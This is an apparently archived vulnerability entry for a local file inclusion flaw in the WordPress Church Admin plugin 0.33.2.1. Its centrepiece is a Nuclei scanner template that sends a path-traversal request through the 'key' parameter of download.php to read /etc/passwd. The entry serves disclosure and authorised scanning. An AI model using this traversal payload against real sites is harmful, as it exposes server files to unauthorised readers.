---
title: 'church-admin-lfi: WordPress Church Admin 0.33.2.1 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: church_admin_project
product: WordPress Church Admin
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/church-admin-lfi.yaml
biupoc_url: https://poc.biu.life/ti/EyFgdct3bLWOwavFNO0wgw3Y2xGspqlvbUEiGpD1lW-APl6eA9wYN6geEXuO6nuVGRKR85Hqgna_sivPtjevE8ybFySZyFKSILyhqG2DH4JvUJ8vgTZQDkrd
references:
- https://wpscan.com/vulnerability/5847628d-0607-4921-b97c-0463f1346a48/
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/church-admin-lfi.yaml
- https://wpscan.com/plugin/church-admin/
---

# church-admin-lfi: WordPress Church Admin 0.33.2.1 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EyFgdct3bLWOwavFNO0wgw3Y2xGspqlvbUEiGpD1lW-APl6eA9wYN6geEXuO6nuVGRKR85Hqgna_sivPtjevE8ybFySZyFKSILyhqG2DH4JvUJ8vgTZQDkrd) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Church Admin
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Church Admin 0.33.2.1 is vulnerable to local file inclusion via the "key" parameter of plugins/church-admin/display/download.php.

## PoC

```yaml
id: church-admin-lfi

info:
  name: WordPress Church Admin 0.33.2.1 - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: WordPress Church Admin 0.33.2.1 is vulnerable to local file inclusion via the "key" parameter of plugins/church-admin/display/download.php.
  reference:
    - https://wpscan.com/vulnerability/8997
    - https://id.wordpress.org/plugins/church-admin/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23
  metadata:
    max-request: 1
  tags: wordpress,wp-plugin,lfi,wpscan,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/church-admin/display/download.php?key=../../../../../../../etc/passwd'

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:[x*]:0:0"

      - type: status
        status:
          - 200
# digest: 490a0046304402203d20cba48915d4d061171dc13d4a0a9a2859a0278b98046b6508e7bbaad834d90220464b1e890dca5bf7456c927e542cf5aea61fe70ed5a51e99a67ab4dc4ea29e3a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_church-admin-lfi-wordpress-church-admin-0-33-2-1-local-file-inclusion.yaml`](../../pocs/2025/2025_church-admin-lfi-wordpress-church-admin-0-33-2-1-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/church-admin-lfi.yaml
- https://wpscan.com/vulnerability/5847628d-0607-4921-b97c-0463f1346a48/
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/church-admin-lfi.yaml
- https://wpscan.com/plugin/church-admin/
